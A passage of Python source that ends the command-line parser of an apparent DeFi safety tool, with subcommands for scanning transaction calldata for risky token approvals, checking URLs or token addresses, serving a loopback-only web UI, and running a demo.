    t.set_defaults(func=cmd_token_risk)

    cd = sub.add_parser("scan-calldata", help="static transaction calldata check (approve / permit / setApprovalForAll ...)")
    cd.add_argument("calldata", help="0x-prefixed hex calldata")
    cd.add_argument("--to", default=None, help="optional target contract address")
    cd.add_argument("--allow-spender", action="append")
    cd.add_argument("--json", action="store_true")
    cd.set_defaults(func=cmd_calldata)

    ck = sub.add_parser("check", help="v1.5 universal one-paste check: URL / token address / explorer link / hex calldata")
    ck.add_argument("input", help="a URL, token address (0x... or Solana), explorer/DexScreener token link, or 0x hex calldata")
    ck.add_argument("--chain", default="ethereum", help="chain for bare 0x token addresses: " + ", ".join(defi_risk.CHAINS))
    ck.add_argument("--file", default=None, help="offline token fixture {dexscreener, goplus} (zero network)")
    ck.add_argument("--timeout", type=float, default=defi_risk.DEFAULT_TIMEOUT)
    ck.add_argument("--json", action="store_true")
    ck.add_argument("--card", action="store_true", help="print only the shareable Risk Card text")
    ck.set_defaults(func=cmd_check)

    w = sub.add_parser("serve", help="hardened local web UI + JSON API (public read-only safety layer only)")
    w.add_argument("--host", default="127.0.0.1")
    w.add_argument("--port", type=int, default=8787)
    w.add_argument("--rate-limit", type=int, default=60, help="requests per minute per client IP")
    w.add_argument("--allow-remote", action="store_true", help="permit binding a non-loopback host (not recommended)")
    w.set_defaults(func=cmd_serve)

    m = sub.add_parser("demo", help="end-to-end demo")
    m.add_argument("--json-out", default=None)
    m.set_defaults(func=cmd_demo)
    return p


def main(argv=None) -> int:
    a = build_parser().parse_args(argv)
    try:
        return a.func(a)
    except (RuntimeError, ValueError, OSError) as e:
        print(f"error: {e}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
